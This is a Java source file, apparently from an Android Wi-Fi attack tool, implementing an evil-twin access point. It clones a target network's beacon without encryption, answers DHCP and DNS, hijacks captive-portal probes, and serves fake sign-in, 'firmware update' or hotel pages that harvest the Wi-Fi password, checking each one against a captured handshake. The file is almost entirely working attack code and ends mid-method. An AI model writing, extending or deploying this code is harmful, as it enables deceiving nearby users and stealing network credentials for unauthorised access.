package opx.wifi.engine.portal;

import android.util.Log;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * In-house open 802.11 AP with DHCP, DNS and a tiny TCP/HTTP captive portal.
 * <p>
 * Native port of the Python {@code opx_ap} userspace AP: the card stays in monitor mode and this
 * class builds every frame itself — open beacon/probe/auth/assoc derived from the target's
 * beacon, 802.11 data with LLC/SNAP, IPv4, UDP for DHCP (with RFC 8910 option 114) and DNS, and
 * a minimal TCP that carries one HTTP request and one response. A submitted password is checked
 * by the caller's {@link Verifier}: a match answers the success page and stops the AP, anything
 * else answers the form again with an error banner.
 */
public final class UserspaceAp {

    /** Caller's vault check: true when the typed password matches the captured handshake. */
    public interface Verifier {
        boolean verify(String password);
    }

    /** Progress lines for the UI monitor. */
    public interface Logger {
        void log(String line);
    }

    private static final byte[] LLC_SNAP = {
            (byte) 0xAA, (byte) 0xAA, 0x03, 0x00, 0x00, 0x00, 0x08, 0x00};
    private static final byte[] BROADCAST = {
            (byte) 0xFF, (byte) 0xFF, (byte) 0xFF, (byte) 0xFF, (byte) 0xFF, (byte) 0xFF};
    public static final String GATEWAY = "192.168.4.1";
    private static final String NETMASK = "255.255.255.0";
    private static final int LEASE_SECONDS = 3600;
    private static final int POOL_FIRST = 10;
    private static final int POOL_LAST = 200;
    private static final int BEACON_INTERVAL_TU = 100;
    private static final long BEACON_PERIOD_MS = 102L;
    private static final int TCP_FIN = 0x01;
    private static final int TCP_SYN = 0x02;
    private static final int TCP_RST = 0x04;
    private static final int TCP_PSH = 0x08;
    private static final int TCP_ACK = 0x10;
    private static final int MAX_REQUEST = 8192;
    private static final double RETRY_SECONDS = 1.0;
    private static final int RETRY_COUNT = 3;
    private static final String PORTAL_URL = "http://" + GATEWAY + "/portal";

    private static final String[] PROBE_PATHS = {
            "/generate_204", "/gen_204", "/curl.txt", "/hotspot-detect.html",
            "/library/test/success.html", "/connecttest.txt", "/ncsi.txt",
            "/canonical.html", "/success.txt", "/check_network_status.txt", "/wifistub.html"};
    private static final String[] PROBE_HOSTS = {
            "connectivitycheck.gstatic.com", "connectivitycheck.android.com",
            "connectivitycheck.platform.hicloud.com", "connectivitycheck.platform.hihonorcloud.com",
            "clients3.google.com", "clients4.google.com", "play.googleapis.com",
            "captive.apple.com", "captive.g.aaplimg.com", "www.msftconnecttest.com",
            "ipv6.msftconnecttest.com", "www.msftncsi.com", "detectportal.firefox.com",
            "connect.rom.miui.com", "wifi.vivo.com.cn", "nmcheck.gnome.org", "kindle-wifi.com"};
    private static final String[] PASSWORD_NAMES = {
            "password", "pass", "passwd", "pwd", "wifi_password", "wpa", "psk",
            "passphrase", "wifi-password"};
    private static final String[] TEMPLATE_TITLES = {
            "Network sign-in", "Router firmware update", "Hotel Wi-Fi"};
    private static final String[] TEMPLATE_BODIES = {
            "This network needs a sign-in before the internet works. "
                    + "Enter the Wi-Fi password to continue.",
            "A required firmware update is waiting. Confirm the Wi-Fi password so the "
                    + "router can finish the update and restore your connection.",
            "Welcome. Enter the room's Wi-Fi password to activate internet access for this stay."};

    /** Everything the AP needs from the radio (injected and received by the engine). */
    public interface Radio {
        void transmit(byte[] frame) throws IOException;

        byte[] mac();
    }

    private final Radio radio;
    private final String ssid;
    private final byte[] bssid;
    private final int channel;
    private final String portalHtml;
    private final String successHtml;
    private final Verifier verify;
    private final Logger log;
    private byte[] beacon;
    private final SecureRandom random = new SecureRandom();
    private int seq;
    private volatile boolean stopped;
    private volatile boolean matched;
    private volatile String failReason = "";
    private final Map<String, String> clients = new LinkedHashMap<>();
    private final Map<String, Conn> conns = new HashMap<>();
    private int nextIp = POOL_FIRST;
    private final Set<String> dnsSeen = new LinkedHashSet<>();
    private final Set<String> rxNotes = new LinkedHashSet<>();
    private final Set<String> seen = new LinkedHashSet<>();
    private boolean twinLogged;
    private int rxCount;
    private int rxElsewhere;
    private int httpHits;
    private Thread thread;

    private static final class Conn {
        String client;
        String peerIp;
        int sport;
        long seq;
        long theirSeq;
        String state = "synack";
        final ByteArrayOutputStream request = new ByteArrayOutputStream();
        byte[] pending;
        long pendingEnd;
        long deadline;
        int tries;
    }

    public UserspaceAp(Radio radio, byte[] bssid, String ssid, int channel,
                       byte[] realBeacon, String portalHtml, String successHtml,
                       Verifier verify, Logger log) {
        this.radio = radio;
        this.ssid = ssid == null || ssid.trim().isEmpty() ? "WiFi" : ssid.trim();
        byte[] mac = bssid == null ? new byte[6] : Arrays.copyOf(bssid, 6);
        if (mac.length != 6 || isZero(mac)) {
            byte[] randomMac = new byte[6];
            random.nextBytes(randomMac);
            randomMac[0] = (byte) ((randomMac[0] & 0xFC) | 0x02);
            mac = randomMac;
        }
        this.bssid = mac;
        this.channel = channel <= 0 ? 1 : channel;
        this.portalHtml = portalHtml == null ? "" : portalHtml;
        this.successHtml = successHtml == null ? "" : successHtml;
        this.verify = verify;
        this.log = log == null ? line -> { } : log;
        this.beacon = openBeacon(realBeacon, this.bssid, this.ssid, this.channel);
        this.seq = random.nextInt(0x1000);
    }

    public boolean matched() {
        return matched;
    }

    public String failReason() {
        return failReason;
    }

    public boolean isRunning() {
        return thread != null && thread.isAlive() && !stopped;
    }

    /** Start the beacon + maintenance thread. */
    public synchronized void start() {
        if (thread != null) return;
        stopped = false;
        log.log("AP starting: '" + ssid + "' on CH " + channel);
        thread = new Thread(() -> {
            try {
                log.log("AP '" + ssid + "' up on CH " + channel + " (" + Mac.text(bssid) + ")");
                long nextStats = 0L;
                while (!stopped) {
                    byte[] frame = beacon.clone();
                    long micros = System.currentTimeMillis() * 1000L;
                    for (int i = 0; i < 8; i++) frame[24 + i] = (byte) (micros >>> (8 * i));
                    try {
                        radio.transmit(frame);
                    } catch (Exception exc) {
                        log.log("AP beacon failed: " + exc.getMessage());
                    }
                    long wake = System.currentTimeMillis() + BEACON_PERIOD_MS;
                    while (!stopped && System.currentTimeMillis() < wake) sleep(20);
                    retransmit();
                    long now = System.currentTimeMillis();
                    if (now >= nextStats) {
                        nextStats = now + 20_000L;
                        synchronized (clients) {
                            log.log("AP: heard " + rxCount + " frame(s), " + clients.size()
                                    + " client(s), " + httpHits + " portal request(s)");
                        }
                    }
                }
            } catch (Exception exc) {
                failReason = String.valueOf(exc.getMessage());
                log.log("AP failed: " + exc.getMessage());
            }
        }, "opx-portal-ap");
        thread.setDaemon(true);
        thread.start();
    }

    public synchronized void stop() {
        stopped = true;
        Thread current = thread;
        thread = null;
        if (current != null) {
            try {
                current.join(1500);
            } catch (InterruptedException interrupted) {
                Thread.currentThread().interrupt();
            }
        }
    }

    // ------------------------------------------------------------------ receive

    /** Feed one received MPDU (radiotap already stripped). */
    public void onFrame(byte[] raw) {
        if (raw == null || raw.length < 24 || stopped) return;
        int fc0 = raw[0] & 0xFF;
        int fc1 = raw[1] & 0xFF;
        int kind = (fc0 >> 2) & 0x03;
        int subtype = (fc0 >> 4) & 0x0F;
        byte[] addr1 = Arrays.copyOfRange(raw, 4, 10);
        byte[] addr2 = Arrays.copyOfRange(raw, 10, 16);
        if (kind == 0 && subtype == 0x08 && Arrays.equals(addr1, BROADCAST)) noteOtherAp(raw);
        if (!Arrays.equals(addr1, bssid) && !Arrays.equals(addr1, BROADCAST)) {
            rxElsewhere++;
            return;
        }
        rxCount++;
        if (kind == 0) {
            if (subtype == 0x04) {
                send(probeResponse(beacon, addr2));
            } else if (subtype == 0x0B) {
                note(addr2, "auth");
                send(authResponse(bssid, addr2, nextSeq()));
            } else if (subtype == 0x00 || subtype == 0x02) {
                note(addr2, "assoc");
                send(assocResponse(beacon, bssid, addr2, subtype == 0x02, nextSeq()));
                String key = Mac.text(addr2);
                synchronized (seen) {
                    if (seen.add(key)) log.log("client " + key + " associated");
                }
            }
            return;
        }
        if (kind != 2 || (fc1 & 0x02) != 0) return;
        if (!Arrays.equals(addr1, bssid)) return;
        String client = Mac.text(addr2);
        note(addr2, "data");
        int length = 24 + ((subtype & 0x08) != 0 ? 2 : 0) + ((fc1 & 0x80) != 0 ? 4 : 0);
        if (raw.length < length + 8) return;
        for (int i = 0; i < 6; i++) {
            if ((raw[length + i] & 0xFF) != (LLC_SNAP[i] & 0xFF)) return;
        }
        byte[] payload = Arrays.copyOfRange(raw, length + 8, raw.length);
        int ether = ((raw[length + 6] & 0xFF) << 8) | (raw[length + 7] & 0xFF);
        if (ether == 0x0806) onArp(addr2, payload);
        else if (ether == 0x0800) onIpv4(addr2, payload);
    }

    private void note(byte[] client, String kind) {
        String key = Mac.text(client) + ":" + kind;
        synchronized (rxNotes) {
            if (rxNotes.size() >= 40 || !rxNotes.add(key)) return;
        }
        log.log("rx " + kind + " from " + Mac.text(client));
    }

    private void noteOtherAp(byte[] raw) {
        if (twinLogged || raw.length < 36) return;
        byte[] bssidFrom = Arrays.copyOfRange(raw, 10, 16);
        if (Arrays.equals(bssidFrom, bssid)) return;
        int i = 36;
        while (i + 2 <= raw.length) {
            int tag = raw[i] & 0xFF;
            int len = raw[i + 1] & 0xFF;
            if (i + 2 + len > raw.length) break;
            if (tag == 0) {
                String name = new String(raw, i + 2, len, StandardCharsets.UTF_8);
                if (name.equals(ssid)) {
                    twinLogged = true;
                    log.log("AP: another '" + ssid + "' AP (" + Mac.text(bssidFrom) + ") is on "
                            + "this channel; a phone may join that one instead");
                }
                return;
            }
            i += 2 + len;
        }
    }

    private void send(byte[] frame) {
        try {
            radio.transmit(frame);
        } catch (Exception exc) {
            log.log("AP transmit failed: " + exc.getMessage());
        }
    }

    private int nextSeq() {
        seq = (seq + 1) & 0xFFF;
        return seq;
    }

    // ------------------------------------------------------------------ ARP / IP

    private void onArp(byte[] client, byte[] packet) {
        if (packet.length < 28) return;
        int oper = ((packet[6] & 0xFF) << 8) | (packet[7] & 0xFF);
        byte[] targetIp = Arrays.copyOfRange(packet, 24, 28);
        if (oper != 1 || !Arrays.equals(targetIp, ip(GATEWAY))) return;
        note(client, "arp");
        byte[] senderMac = Arrays.copyOfRange(packet, 8, 14);
        byte[] senderIp = Arrays.copyOfRange(packet, 14, 18);
        send(dataFrame(bssid, client, concat(LLC_SNAP,
                arpReply(bssid, ip(GATEWAY), senderMac, senderIp)), null));
    }

    private void onIpv4(byte[] client, byte[] packet) {
        if (packet.length < 20 || ((packet[0] & 0xF0) >> 4) != 4) return;
        int headerLength = (packet[0] & 0x0F) * 4;
        int total = ((packet[2] & 0xFF) << 8) | (packet[3] & 0xFF);
        if (total > 0 && total < packet.length) packet = Arrays.copyOf(packet, total);
        int protocol = packet[9] & 0xFF;
        String src = ipText(packet, 12);
        String dst = ipText(packet, 16);
        byte[] body = Arrays.copyOfRange(packet, Math.min(headerLength, packet.length), packet.length);
        if (protocol == 17 && body.length >= 8) {
            int sport = ((body[0] & 0xFF) << 8) | (body[1] & 0xFF);
            int dport = ((body[2] & 0xFF) << 8) | (body[3] & 0xFF);
            int ulen = ((body[4] & 0xFF) << 8) | (body[5] & 0xFF);
            int end = Math.min(body.length, Math.max(8, ulen));
            byte[] data = Arrays.copyOfRange(body, 8, end);
            if (dport == 67) onDhcp(client, data);
            else if (dport == 53) onDns(client, data, sport);
        } else if (protocol == 6 && body.length >= 20) {
            onTcp(client, src, dst, body);
        }
    }

    // ------------------------------------------------------------------ DHCP / DNS

    private String lease(byte[] client) {
        String key = Mac.text(client);
        synchronized (clients) {
            String existing = clients.get(key);
            if (existing != null) return existing;
            String ip = "192.168.4." + nextIp;
            clients.put(key, ip);
            nextIp++;
            if (nextIp > POOL_LAST) nextIp = POOL_FIRST;
            log.log("leased " + ip + " to " + key);
            return ip;
        }
    }

    private void onDhcp(byte[] client, byte[] data) {
        note(client, "dhcp");
        String lease = lease(client);
        byte[] reply = dhcpReply(data, lease);
        if (reply == null) return;
        boolean broadcast = data.length < 12
                || ((((data[10] & 0xFF) << 8) | (data[11] & 0xFF)) & 0x8000) != 0;
        byte[] udp = udp(67, 68, reply);
        if (broadcast) {
            sendIp(client, ipv4(GATEWAY, "255.255.255.255", 17, udp), BROADCAST);
        } else {
            sendIp(client, ipv4(GATEWAY, lease, 17, udp), null);
        }
    }

    private void onDns(byte[] client, byte[] data, int sport) {
        byte[] reply = dnsReply(data, GATEWAY);
        if (reply == null || data.length < 8) return;
        String name = dnsName(data);
        synchronized (dnsSeen) {
            if (!name.isEmpty() && dnsSeen.size() < 25 && dnsSeen.add(name)) {
                log.log("dns from " + Mac.text(client) + ": " + name);
            }
        }
        byte[] packet = ipv4(GATEWAY, clientIp(client), 17, udp(53, sport, reply));
        sendIp(client, packet, null);
    }

    private String clientIp(byte[] client) {
        synchronized (clients) {
            String ip = clients.get(Mac.text(client));
            return ip == null ? "192.168.4.2" : ip;
        }
    }

    private void sendIp(byte[] client, byte[] packet, byte[] dest) {
        byte[] frame = dataFrame(bssid, client, concat(LLC_SNAP, packet), dest);
        send(frame);
    }

    // ------------------------------------------------------------------ TCP / HTTP

    private void onTcp(byte[] client, String src, String dst, byte[] segment) {
        int sport = ((segment[0] & 0xFF) << 8) | (segment[1] & 0xFF);
        long seq = readU32(segment, 4);
        long ack = readU32(segment, 8);
        int flags = segment[13] & 0xFF;
        int offset = ((segment[12] & 0xF0) >> 4) * 4;
        byte[] payload = offset >= segment.length
                ? new byte[0] : Arrays.copyOfRange(segment, offset, segment.length);
        String key = Mac.text(client) + ":" + sport;
        Conn conn = conns.get(key);
        if (conn == null) {
            if ((flags & TCP_SYN) == 0) return;
            note(client, "http");
            conn = new Conn();
            conn.client = Mac.text(client);
            conn.peerIp = src;
            conn.sport = sport;
            conn.seq = ((long) (random.nextInt() & 0x7FFFFFFF)) & 0xFFFFFFFFL;
            conn.theirSeq = (seq + 1) & 0xFFFFFFFFL;
            conns.put(key, conn);
            byte[] synack = tcp(GATEWAY, src, 80, sport, conn.seq, conn.theirSeq,
                    TCP_SYN | TCP_ACK, new byte[0]);
            conn.seq = (conn.seq + 1) & 0xFFFFFFFFL;
            conn.pending = synack;
            conn.pendingEnd = conn.seq;
            conn.deadline = System.currentTimeMillis() + (long) (RETRY_SECONDS * 1000);
            sendIp(client, ipv4(GATEWAY, src, 6, synack), null);
            return;
        }
        if ((flags & TCP_RST) != 0) {
            conns.remove(key);
            return;
        }
        if ((flags & TCP_SYN) != 0) return;
        if ((flags & TCP_ACK) != 0 && conn.pending != null && ack == conn.pendingEnd) {
            conn.pending = null;
            if ("synack".equals(conn.state)) conn.state = "open";
        }
        if (payload.length > 0) {
            if (seq != conn.theirSeq) {
                tcpAck(conn);
                return;
            }
            conn.theirSeq = (conn.theirSeq + payload.length) & 0xFFFFFFFFL;
            if (conn.request.size() < MAX_REQUEST) conn.request.write(payload, 0, payload.length);
            byte[] request = conn.request.toByteArray();
            if (indexOf(request, new byte[]{'\r', '\n', '\r', '\n'}) >= 0
                    && requestComplete(request)) {
                answerHttp(conn);
            } else {
                tcpAck(conn);
            }
            return;
        }
        if ((flags & TCP_FIN) != 0) {
            tcpAck(conn);
            conns.remove(key);
            return;
        }
        if ((flags & TCP_ACK) != 0 && conn.pending == null && "closed".equals(conn.state)) {
            conns.remove(key);
        }
    }

    private static boolean requestComplete(byte[] request) {
        int split = indexOf(request, new byte[]{'\r', '\n', '\r', '\n'});
        if (split < 0) return false;
        String head = new String(request, 0, split, StandardCharsets.ISO_8859_1);
        int length = 0;
        String[] lines = head.split("\r\n");
        for (int i = 1; i < lines.length; i++) {
            String line = lines[i];
            if (line.toLowerCase(Locale.US).startsWith("content-length:")) {
                try {
                    length = Integer.parseInt(line.substring(line.indexOf(':') + 1).trim());
                } catch (NumberFormatException ignored) {
                    length = 0;
                }
            }
        }
        return request.length - (split + 4) >= length;
    }

    private void tcpAck(Conn conn) {
        byte[] segment = tcp(GATEWAY, conn.peerIp, 80, conn.sport, conn.seq, conn.theirSeq,
                TCP_ACK, new byte[0]);
        sendIp(rawMac(conn.client), ipv4(GATEWAY, conn.peerIp, 6, segment), null);
    }

    private void answerHttp(Conn conn) {
        httpHits++;
        byte[] request = conn.request.toByteArray();
        String[] first = requestLine(request);
        String method = first[0];
        String path = first[1];
        String host = first[2];
        Map<String, String> fields = httpFields(request);
        String password = passwordFrom(fields);
        if (!fields.isEmpty()) {
            StringBuilder shown = new StringBuilder();
            for (Map.Entry<String, String> entry : fields.entrySet()) {
                if (shown.length() > 0) shown.append(", ");
                shown.append(entry.getKey()).append('=').append(entry.getValue());
            }
            String text = shown.toString();
            log.log("portal form from " + conn.client + ": "
                    + (text.length() > 200 ? text.substring(0, 200) : text));
        }
        if (password == null) {
            conn.request.reset();
            if ("GET".equals(method) && isCaptiveProbe(host, path)) {
                log.log("captive probe from " + conn.client + ": " + host + path);
                respond(conn, redirectResponse(PORTAL_URL));
                return;
            }
            if ("GET".equals(method)) {
                log.log("portal page from " + conn.client + ": "
                        + (host.isEmpty() ? "-" : host) + path);
            }
            respond(conn, httpResponse(formPage("")));
            return;
        }
        boolean ok = false;
        try {
            ok = verify != null && verify.verify(password);
        } catch (Exception ignored) {
            ok = false;
        }
        if (ok) {
            matched = true;
            log.log("portal password matched the handshake; closing the AP");
            respond(conn, httpResponse(successPage()));
            new Thread(() -> {
                sleep(800);
                stopped = true;
            }, "opx-portal-done").start();
        } else {
            log.log("portal password did not match; keeping the AP up");
            respond(conn, httpResponse(formPage("Incorrect password. Try again.")));
        }
    }

    private String formPage(String error) {
        if (!portalHtml.isEmpty()) {
            return error.isEmpty() ? portalHtml : portalErrorPage(portalHtml, error);
        }
        return page(TEMPLATE_TITLES[0], TEMPLATE_BODIES[0], ssid, error);
    }

    private String successPage() {
        if (!successHtml.isEmpty()) return successHtml;
        return page("Connected", "The Wi-Fi password was accepted.", ssid, "");
    }

    private void respond(Conn conn, String responseText) {
        byte[] response = responseText.getBytes(StandardCharsets.UTF_8);
        byte[] segment = tcp(GATEWAY, conn.peerIp, 80, conn.sport, conn.seq, conn.theirSeq,
                TCP_ACK | TCP_PSH | TCP_FIN, response);
        conn.seq = (conn.seq + response.length + 1) & 0xFFFFFFFFL;
        conn.pending = segment;
        conn.pendingEnd = conn.seq;
        conn.deadline = System.currentTimeMillis() + (long) (RETRY_SECONDS * 1000);
        conn.tries = 0;
        conn.state = "closed";
        conn.request.reset();
        sendIp(rawMac(conn.client), ipv4(GATEWAY, conn.peerIp, 6, segment), null);
    }

    private void retransmit() {
        long now = System.currentTimeMillis();
        for (Iterator<Map.Entry<String, Conn>> it = conns.entrySet().iterator(); it.hasNext(); ) {
            Conn conn = it.next().getValue();
            if (conn.pending == null || now < conn.deadline) continue;
            if (conn.tries >= RETRY_COUNT) {
                it.remove();
                continue;
            }
            conn.tries++;
            conn.deadline = now + (long) (RETRY_SECONDS * 1000);
            sendIp(rawMac(conn.client), ipv4(GATEWAY, conn.peerIp, 6, conn.pending), null);
        }
    }

    // ------------------------------------------------------------------ portal html / http

    public static String readHtml(String path) {
        if (path == null || path.isEmpty()) return "";
        File file = new File(path);
        if (!file.isFile()) return "";
        try (FileInputStream in = new FileInputStream(file)) {
            byte[] data = new byte[(int) Math.min(file.length(), 2_000_000L)];
            int read = in.read(data);
            return read <= 0 ? "" : new String(data, 0, read, StandardCharsets.UTF_8);
        } catch (IOException ignored) {
            return "";
        }
    }

    /** Make a catalog page submittable: POST to us, with a password field when it has none. */
    public static String preparePortalHtml(String markup, String ssid) {
        if (markup == null || markup.isEmpty()) return "";
        String page = Pattern.compile("<form\\b[^>]*>", Pattern.CASE_INSENSITIVE)
                .matcher(markup)
                .replaceFirst(Matcher.quoteReplacement("<form method=\"post\" action=\"/\">"));
        if (Pattern.compile("type\\s*=\\s*[\"']?password", Pattern.CASE_INSENSITIVE)
                .matcher(page).find()) {
            return page;
        }
        String field = "<div style=\"margin-top:14px\">"
                + "<label for=\"wifi-password\" style=\"display:block;font-size:.8rem;"
                + "margin-bottom:6px\">Wi-Fi password</label>"
                + "<input id=\"wifi-password\" name=\"password\" type=\"password\" "
                + "autocomplete=\"off\" required style=\"width:100%;padding:.6rem;"
                + "border:1px solid #d1d5db;border-radius:8px;font-size:1rem\">"
                + "<button type=\"submit\" style=\"margin-top:12px;width:100%;padding:.7rem;"
                + "border:0;border-radius:8px;background:#111827;color:#fff;font-size:1rem\">"
                + "Connect to " + escape(ssid) + "</button></div>";
        String lower = page.toLowerCase(Locale.US);
        int closing = lower.lastIndexOf("</form>");
        if (closing >= 0) return page.substring(0, closing) + field + page.substring(closing);
        return page + "<form method=\"post\" action=\"/\">" + field + "</form>";
    }

    public static String portalErrorPage(String markup, String message) {
        String banner = "<div style=\"margin:0 0 14px;padding:10px 12px;border-radius:8px;"
                + "background:#fee2e2;color:#991b1b;font:14px system-ui,sans-serif\">"
                + escape(message) + "</div>";
        String lower = markup.toLowerCase(Locale.US);
        int body = lower.indexOf("<body");
        if (body >= 0) {
            int close = markup.indexOf('>', body);
            if (close >= 0) return markup.substring(0, close + 1) + banner + markup.substring(close + 1);
        }
        return banner + markup;
    }

    public static String httpResponse(String body) {
        return httpResponse(body, "200 OK", null);
    }

    public static String httpResponse(String body, String status, String location) {
        byte[] raw = body.getBytes(StandardCharsets.UTF_8);
        String head = "HTTP/1.1 " + status + "\r\nContent-Type: text/html; charset=utf-8\r\n"
                + "Content-Length: " + raw.length + "\r\nConnection: close\r\n"
                + "Cache-Control: no-store\r\n"
                + (location == null ? "" : "Location: " + location + "\r\n")
                + "\r\n";
        return head + body;
    }

    public static String redirectResponse(String location) {
        String link = escape(location);
        String body = "<!doctype html><html><head><meta charset=\"utf-8\">"
                + "<meta http-equiv=\"refresh\" content=\"0;url=" + link + "\">"
                + "<title>Sign in</title></head><body>"
                + "<p><a href=\"" + link + "\">Sign in to this network</a></p></body></html>";
        return httpResponse(body, "302 Found", location);
    }

    public static boolean isCaptiveProbe(String host, String path) {
        String lower = path == null || path.isEmpty() ? "/" : path.toLowerCase(Locale.US);
        for (String probe : PROBE_PATHS) if (lower.endsWith(probe)) return true;
        if (lower.equals("/") || lower.isEmpty()) return false;
        String name = host == null ? "" : host.toLowerCase(Locale.US);
        for (String probe : PROBE_HOSTS) if (name.equals(probe)) return true;
        return false;
    }

    /** Method, path (no query) and Host of an HTTP request; blanks when it is not one. */
    static String[] requestLine(byte[] request) {
        String text = new String(request, StandardCharsets.ISO_8859_1);
        String[] lines = text.split("\r\n", -1);
        String method = "";
        String path = "/";
        if (lines.length > 0) {
            String[] parts = lines[0].split(" ");
            if (parts.length > 0) method = parts[0].toUpperCase(Locale.US);
            if (parts.length > 1) {
                int query = parts[1].indexOf('?');
                path = query >= 0 ? parts[1].substring(0, query) : parts[1];
                if (path.isEmpty()) path = "/";
            }
        }
        String host = "";
        for (int i = 1; i < lines.length; i++) {
            if (lines[i].toLowerCase(Locale.US).startsWith("host:")) {
                host = lines[i].substring(5).trim();
                break;
            }
        }
        int colon = host.indexOf(':');
        return new String[]{method, path, (colon >= 0 ? host.substring(0, colon) : host)
                .toLowerCase(Locale.US)};
    }

    /** Every form field of a POST (or a GET query), first value per name. */
    public static Map<String, String> httpFields(byte[] request) {
        String text = new String(request, StandardCharsets.ISO_8859_1);
        int split = text.indexOf("\r\n\r\n");
        String head = split >= 0 ? text.substring(0, split) : text;
        String body = split >= 0 ? text.substring(split + 4) : "";
        String[] lines = head.split("\r\n", -1);
        String[] parts = lines[0].split(" ");
        if (parts.length < 2) return new LinkedHashMap<>();
        String method = parts[0].toUpperCase(Locale.US);
        String target = parts[1];
        String raw;
        if ("POST".equals(method)) {
            int length = -1;
            for (int i = 1; i < lines.length; i++) {
                if (lines[i].toLowerCase(Locale.US).startsWith("content-length:")) {
                    try {
                        length = Integer.parseInt(lines[i].substring(15).trim());
                    } catch (NumberFormatException ignored) {
                        length = -1;
                    }
                    break;
                }
            }
            if (length >= 0 && length < body.length()) body = body.substring(0, length);
            raw = body;
        } else if ("GET".equals(method)) {
            int query = target.indexOf('?');
            raw = query >= 0 ? target.substring(query + 1) : "";
        } else {
            return new LinkedHashMap<>();
        }
        Map<String, String> fields = new LinkedHashMap<>();
        try {
            for (String pair : raw.split("&")) {
                if (pair.isEmpty()) continue;
                int eq = pair.indexOf('=');
                String name = URLDecoder.decode(eq >= 0 ? pair.substring(0, eq) : pair, "UTF-8");
                String value = eq >= 0
                        ? URLDecoder.decode(pair.substring(eq + 1), "UTF-8") : "";
                if (!fields.containsKey(name)) fields.put(name, value);
            }
        } catch (Exception ignored) {
            // Malformed encoding behaves like an empty body.
        }
        return fields;
    }

    public static String passwordFrom(Map<String, String> fields) {
        for (String name : PASSWORD_NAMES) {
            String value = fields.get(name);
            if (value != null && !value.isEmpty()) return value;
        }
        return null;
    }

    static String page(String title, String body, String ssid, String error) {
        String notice = error == null || error.isEmpty()
                ? "" : "<p class=\"err\">" + escape(error) + "</p>";
        return "<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">"
                + "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
                + "<title>" + escape(title) + "</title><style>"
                + "body{font-family:system-ui,sans-serif;margin:0;background:#eef1f6;color:#15181d}"
                + "main{max-width:22rem;margin:12vh auto;background:#fff;border-radius:14px;"
                + "padding:1.6rem;box-shadow:0 10px 30px #0001}"
                + "h1{font-size:1.15rem;margin:0 0 .4rem}p{color:#4b5563;font-size:.92rem}"
                + ".err{color:#b91c1c}label{display:block;font-size:.78rem;margin:.8rem 0 .25rem;"
                + "color:#374151}input{width:100%;padding:.6rem;border:1px solid #d1d5db;"
                + "border-radius:8px;font-size:1rem}button{margin-top:1rem;width:100%;padding:.7rem;"
                + "border:0;border-radius:8px;background:#111827;color:#fff;font-size:1rem}"
                + ".ok{color:#047857}</style></head><body><main>"
                + "<h1>" + escape(title) + "</h1><p>" + escape(body) + "</p>"
                + "<p><strong>" + escape(ssid) + "</strong></p>" + notice
                + "<form method=\"post\" action=\"/\">"
                + "<label for=\"password\">Network password</label>"
                + "<input id=\"password\" name=\"password\" type=\"password\" "
                + "autocomplete=\"off\" required>"
                + "<button type=\"submit\">Connect</button></form></main></body></html>";
    }

    private static String escape(String text) {
        if (text == null) return "";
        return text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                .replace("\"", "&quot;").replace("'", "&#39;");
    }

    // ------------------------------------------------------------------ frame builders

    /** The target's beacon as an open AP: privacy and every RSN/WPA element removed. */
    public static byte[] openBeacon(byte[] realBeacon, byte[] bssid, String ssid, int channel) {
        byte[] name = ssid == null ? new byte[0] : Arrays.copyOf(
                ssid.getBytes(StandardCharsets.UTF_8), Math.min(32,
                        ssid.getBytes(StandardCharsets.UTF_8).length));
        if (realBeacon == null || realBeacon.length < 36) {
            return minimalBeacon(bssid, name, channel);
        }
        byte[] head = Arrays.copyOf(realBeacon, 36);
        head[0] = (byte) 0x80;
        head[1] = 0x00;
        for (int i = 0; i < 6; i++) {
            head[10 + i] = bssid[i];
            head[16 + i] = bssid[i];
        }
        head[34] = (byte) (head[34] & ~0x10);
        for (int i = 24; i < 32; i++) head[i] = 0;
        ByteArrayOutputStream tags = new ByteArrayOutputStream();
        boolean hasSsid = false;
        int i = 36;
        while (i + 2 <= realBeacon.length) {
            int tag = realBeacon[i] & 0xFF;
            int len = realBeacon[i + 1] & 0xFF;
            if (i + 2 + len > realBeacon.length) break;
            int elementStart = i;
            i += 2 + len;
            if (tag == 0x30 || tag == 0xF4) continue;
            if (tag == 5) continue;
            if (tag == 0xDD && len >= 4 && (realBeacon[elementStart + 2] & 0xFF) == 0x00
                    && (realBeacon[elementStart + 3] & 0xFF) == 0x50
                    && (realBeacon[elementStart + 4] & 0xFF) == 0xF2
                    && (realBeacon[elementStart + 5] & 0xFF) == 0x01) continue;
            if (tag == 0) {
                tags.write(0);
                tags.write(name.length);
                tags.write(name, 0, name.length);
                hasSsid = true;
            } else if (tag == 3) {
                tags.write(3);
                tags.write(1);
                tags.write(channel & 0xFF);
            } else {
                tags.write(realBeacon, elementStart, 2 + len);
            }
        }
        if (!hasSsid) {
            ByteArrayOutputStream withSsid = new ByteArrayOutputStream();
            withSsid.write(0);
            withSsid.write(name.length);
            withSsid.write(name, 0, name.length);
            byte[] rest = tags.toByteArray();
            withSsid.write(rest, 0, rest.length);
            tags = withSsid;
        }
        return concat(head, tags.toByteArray());
    }

    private static byte[] minimalBeacon(byte[] bssid, byte[] name, int channel) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        out.write(0x80);
        out.write(0x00);
        out.write(0x00);
        out.write(0x00);
        out.write(BROADCAST, 0, 6);
        out.write(bssid, 0, 6);
        out.write(bssid, 0, 6);
        out.write(0x00);
        out.write(0x00);
        for (int i = 0; i < 8; i++) out.write(0);
        out.write(BEACON_INTERVAL_TU & 0xFF);
        out.write((BEACON_INTERVAL_TU >> 8) & 0xFF);
        out.write(0x01);
        out.write(0x00);
        out.write(0);
        out.write(name.length);
        out.write(name, 0, name.length);
        byte[] rates = {(byte) 0x82, (byte) 0x84, (byte) 0x8B, (byte) 0x96,
                0x0C, 0x12, 0x18, 0x24};
        out.write(1);
        out.write(rates.length);
        out.write(rates, 0, rates.length);
        out.write(3);
        out.write(1);
        out.write(channel & 0xFF);
        out.write(5);
        out.write(4);
        out.write(0);
        out.write(1);
        out.write(0);
        out.write(0);
        return out.toByteArray();
    }

    public static byte[] probeResponse(byte[] beacon, byte[] client) {
        byte[] head = Arrays.copyOf(beacon, 36);
